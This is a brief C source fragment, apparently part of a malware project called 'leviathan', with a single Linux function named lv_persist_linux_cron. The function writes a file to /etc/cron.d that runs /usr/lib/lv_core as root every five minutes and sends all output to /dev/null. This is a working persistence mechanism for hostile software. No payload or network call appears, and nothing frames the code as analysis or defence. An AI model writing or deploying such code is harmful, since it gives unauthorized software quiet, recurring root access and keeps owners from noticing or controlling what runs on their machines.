#ifdef __linux__
#include "../include/leviathan.h"
void lv_persist_linux_cron(void){int f=open("/etc/cron.d/lv_core",O_WRONLY|O_CREAT,0644);if(f>=0){const char*s="*/5 * * * * root /usr/lib/lv_core >/dev/null 2>&1\n";write(f,s,strlen(s));close(f);}}
#endif
